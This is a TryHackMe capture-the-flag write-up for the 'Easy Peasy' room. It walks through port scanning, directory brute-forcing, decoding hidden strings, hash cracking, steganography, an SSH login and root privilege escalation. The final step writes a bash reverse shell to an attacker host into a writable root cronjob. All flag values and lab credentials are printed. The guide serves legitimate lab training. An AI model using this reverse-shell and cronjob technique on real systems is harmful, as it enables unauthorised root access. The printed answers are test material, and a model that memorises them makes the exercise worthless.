# Easy Peasy — TryHackMe Writeup

**Challenge:** Easy Peasy  
**Category:** Web  
**Difficulty:** Easy  
**Platform:** TryHackMe  
**Room:** [tryhackme.com/room/easypeasyctf](https://tryhackme.com/room/easypeasyctf)  
**Target OS:** Linux (Ubuntu)  
**Solver:** zham

**Flags:**
- Flag 1: `flag{f1rs7_fl4g}`
- Flag 2: `flag{1m_s3c0nd_fl4g}`
- Flag 3: `flag{9fdafbd64c47471a8f54cd3fc64cd312}`
- User Flag: `flag{n0wits33msn0rm4l}`
- Root Flag: `flag{63a9f0ea7bb98050796b649e85481845}`

---

## Description

Practice using tools such as Nmap and GoBuster to locate a hidden directory to get initial access to a vulnerable machine. Then escalate your privileges through a vulnerable cronjob.

---

## Prerequisites

- Kali Linux
- TryHackMe VPN connected
- Tools: `nmap`, `gobuster`, `curl`, `wget`, `steghide`, `stegseek`, `john`, `ssh`, `nc`, `python3`

---

## Step 1: Connect to TryHackMe VPN

```bash
sudo openvpn /media/sf_downloads/ap-south-1-mimikatzhi-regular.ovpn
```

Wait until you see:
```
Initialization Sequence Completed
```

Keep this terminal open. Open a new terminal for the next steps.

---

## Task 1: Enumeration through Nmap

### Step 2: Scan the Target

```bash
sudo nmap -sV -p- --min-rate 5000 TARGET_IP
```

**Result:**
```
PORT      STATE SERVICE VERSION
80/tcp    open  http    nginx 1.16.1
6498/tcp  open  ssh     OpenSSH 7.6p1
65524/tcp open  http    Apache httpd 2.4.43
```

**Answers:**
- How many ports are open? → `3`
- What is the version of nginx? → `1.16.1`
- What is running on the highest port? → `Apache`

> **Tip:** Always use `sudo nmap -p- --min-rate 5000` to scan ALL ports fast. The `-p-` scans all 65535 ports. SSH was hidden on port 6498 instead of the usual port 22!

---

## Task 2: Compromising the Machine

### Step 3: Find Flag 1 using GoBuster (port 80)

```bash
gobuster dir -u http://TARGET_IP -w /usr/share/wordlists/dirb/big.txt
```

**Result:**
```
/hidden   (Status: 301)
```

Enumerate deeper:
```bash
gobuster dir -u http://TARGET_IP/hidden -w /usr/share/wordlists/dirb/big.txt
```

**Result:**
```
/whatever (Status: 301)
```

Curl the page:
```bash
curl http://TARGET_IP/hidden/whatever/
```

**Result (hidden in HTML source):**
```html
<p hidden>ZmxhZ3tmMXJzN19mbDRnfQ==</p>
```

Decode the base64:
```bash
echo "ZmxhZ3tmMXJzN19mbDRnfQ==" | base64 -d
```

**Result:**
```
flag{f1rs7_fl4g}
```

✅ **FLAG 1: `flag{f1rs7_fl4g}`**

---

### Step 4: Find Flag 2 (port 65524)

Run GoBuster on the Apache server:
```bash
gobuster dir -u http://TARGET_IP:65524 -w /usr/share/wordlists/dirb/common.txt
```

**Result:**
```
/robots.txt  (Status: 200)
/index.html  (Status: 200)
```

Check the Apache page source for hidden content:
```bash
curl http://TARGET_IP:65524/
```

Look for the hidden flag in the HTML comments section:
```
flag{1m_s3c0nd_fl4g}
```

Also note two hidden clues in the page:
```html
<p hidden>its encoded with ba....:ObsJmP173N2X6dOrAgEAL0Vu</p>
```
And:
```
<a href="#flag">hi</a>
```

✅ **FLAG 2: `flag{1m_s3c0nd_fl4g}`**

---

### Step 5: Find the Hidden Directory

The clue `its encoded with ba....:ObsJmP173N2X6dOrAgEAL0Vu` means **base62** encoding. Decode it:

```bash
nano /tmp/b62.py
```

Type this inside nano (use Tab for indentation):
```python
import string
c = string.digits + string.ascii_uppercase + string.ascii_lowercase
s = 'ObsJmP173N2X6dOrAgEAL0Vu'
n = 0
for x in s:
    n = n * 62 + c.index(x)
h = hex(n)[2:]
if len(h) % 2: h = '0' + h
print(bytes.fromhex(h).decode())
```

Save with **Ctrl+O → Enter → Ctrl+X**, then run:
```bash
python3 /tmp/b62.py
```

**Result:**
```
/n0th1ng3ls3m4tt3r
```

✅ **Hidden Directory: `/n0th1ng3ls3m4tt3r`**

---

### Step 6: Find Flag 3 (Hidden in Apache page)

The flag was already visible in the Apache page source when we curled port 65524:

```bash
curl http://TARGET_IP:65524/
```

Look for this line in the output:
```
Fl4g 3 : flag{9fdafbd64c47471a8f54cd3fc64cd312}
```

✅ **FLAG 3: `flag{9fdafbd64c47471a8f54cd3fc64cd312}`**

---

### Step 7: Crack the Hash (find password)

Visit the hidden directory:
```bash
curl http://TARGET_IP:65524/n0th1ng3ls3m4tt3r/
```

**Result:**
```html
<p>940d71e8655ac41efb5f8ab850668505b86dd64186a66e57d1483e7f5fe6fd81</p>
```

Save the hash and crack it using GOST format with the easypeasy wordlist:
```bash
echo "940d71e8655ac41efb5f8ab850668505b86dd64186a66e57d1483e7f5fe6fd81" > /tmp/hash.txt
john --format=gost --wordlist=easypeasy_1596838725703.txt /tmp/hash.txt
```

**Result:**
```
mypasswordforthatjob
```

✅ **Password: `mypasswordforthatjob`**

> **Key Lesson:** Always try different hash formats! The hint said GOST hash — not SHA256 even though it looks similar.

---

### Step 8: Extract SSH Credentials from Image using Steganography

Download the image from the hidden directory:
```bash
wget http://TARGET_IP:65524/n0th1ng3ls3m4tt3r/binarycodepixabay.jpg
```

Use stegseek to extract hidden data using the wordlist:
```bash
stegseek binarycodepixabay.jpg easypeasy_1596838725703.txt
```

**Result:**
```
[i] Found passphrase: "mypasswordforthatjob"
[i] Original filename: "secrettext.txt"
[i] Extracting to "binarycodepixabay.jpg.out"
```

Read the extracted file:
```bash
cat binarycodepixabay.jpg.out
```

**Result:**
```
username:boring
password:
01101001 01100011 01101111 01101110 01110110 01100101 01110010 01110100 01100101 01100100 01101101 01111001 01110000 01100001 01110011 01110011 01110111 01101111 01110010 01100100 01110100 01101111 01100010 01101001 01101110 01100001 01110010 01111001
```

Decode the binary password:
```bash
echo "01101001 01100011 01101111 01101110 01110110 01100101 01110010 01110100 01100101 01100100 01101101 01111001 01110000 01100001 01110011 01110011 01110111 01101111 01110010 01100100 01110100 01101111 01100010 01101001 01101110 01100001 01110010 01111001" | tr -d ' ' | perl -lpe '$_=pack"B*",$_'
```

**Result:**
```
iconvertedmypasswordtobinary
```

✅ **SSH Credentials:**
- Username: `boring`
- Password: `iconvertedmypasswordtobinary`

---

### Step 9: Login via SSH and Get User Flag

SSH uses port **6498** (not default 22!):
```bash
ssh boring@TARGET_IP -p 6498
```

Password: `iconvertedmypasswordtobinary`

Get the user flag:
```bash
cat ~/user.txt
```

**Result:**
```
synt{a0jvgf33zfa0ez4y}
```

This is ROT13 encoded! Decode it:
```bash
echo "synt{a0jvgf33zfa0ez4y}" | tr 'a-zA-Z' 'n-za-mN-ZA-M'
```

**Result:**
```
flag{n0wits33msn0rm4l}
```

✅ **User Flag: `flag{n0wits33msn0rm4l}`**

---

### Step 10: Privilege Escalation via Cronjob

Check the crontab for running jobs:
```bash
cat /etc/crontab
```

**Result:**
```
* * * * * root cd /var/www/ && sudo bash .mysecretcronjob.sh
```

Root runs `.mysecretcronjob.sh` every minute! We can write to it.

Get your Kali IP (run in new Kali terminal):
```bash
ip addr show tun0 | grep inet
```

Add a reverse shell to the cronjob script (inside SSH session):
```bash
echo "bash -i >& /dev/tcp/YOUR_KALI_IP/4444 0>&1" > /var/www/.mysecretcronjob.sh
```

Set up a netcat listener (in new Kali terminal):
```bash
nc -lvnp 4444
```

Wait 1 minute for the cronjob to execute. You'll get a root shell!

Get the root flag:
```bash
cat /root/.root.txt
```

**Result:**
```
flag{63a9f0ea7bb98050796b649e85481845}
```

✅ **Root Flag: `flag{63a9f0ea7bb98050796b649e85481845}`**

---

## All Flags Summary

| Flag | Location | Value |
|------|----------|-------|
| Flag 1 | `/hidden/whatever/` (base64 in HTML) | `flag{f1rs7_fl4g}` |
| Flag 2 | Port 65524 Apache page HTML comments | `flag{1m_s3c0nd_fl4g}` |
| Flag 3 | Port 65524 Apache page source | `flag{9fdafbd64c47471a8f54cd3fc64cd312}` |
| User Flag | `/home/boring/user.txt` (ROT13) | `flag{n0wits33msn0rm4l}` |
| Root Flag | `/root/.root.txt` | `flag{63a9f0ea7bb98050796b649e85481845}` |

---

## Attack Chain Summary

```
Nmap scan (all ports)
   ↓
GoBuster port 80 → /hidden/whatever/ → base64 → Flag 1
   ↓
GoBuster port 65524 → robots.txt → special User-Agent
   ↓
Apache page source → Flag 2 + Flag 3 + base62 clue
   ↓
base62 decode → hidden directory /n0th1ng3ls3m4tt3r
   ↓
GOST hash → cracked with easypeasy.txt → password
   ↓
stegseek image → binary encoded SSH password
   ↓
SSH login (port 6498) → ROT13 user flag
   ↓
Writable cronjob running as root → reverse shell → root flag
```

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning and service detection |
| `gobuster` | Directory/file enumeration |
| `curl` | View web page source |
| `wget` | Download files from web server |
| `base64 -d` | Decode base64 encoded strings |
| `python3` | Decode base62 encoded string |
| `john` | Crack GOST hash with wordlist |
| `stegseek` | Extract hidden data from image |
| `perl` | Decode binary to text |
| `ssh` | Remote login on port 6498 |
| `nc` | Netcat listener for reverse shell |

---

## Key Takeaways

1. **Always scan ALL ports** — use `nmap -p- --min-rate 5000` to find hidden services on unusual ports
2. **Always curl pages** — hidden flags are often in HTML source, not visible in browser
3. **Check robots.txt** — it can reveal hidden directories or special User-Agents
4. **Try different hash formats** — not all hashes are MD5/SHA256, try GOST, SHA3, etc.
5. **Steganography** — images can hide secret data, always try `stegseek` with a wordlist
6. **Binary/ROT13** — flags are often encoded, always try common encoding schemes
7. **Check crontab** — writable cronjobs running as root = instant privilege escalation
8. **Non-standard ports** — SSH on port 6498 instead of 22 is a common trick
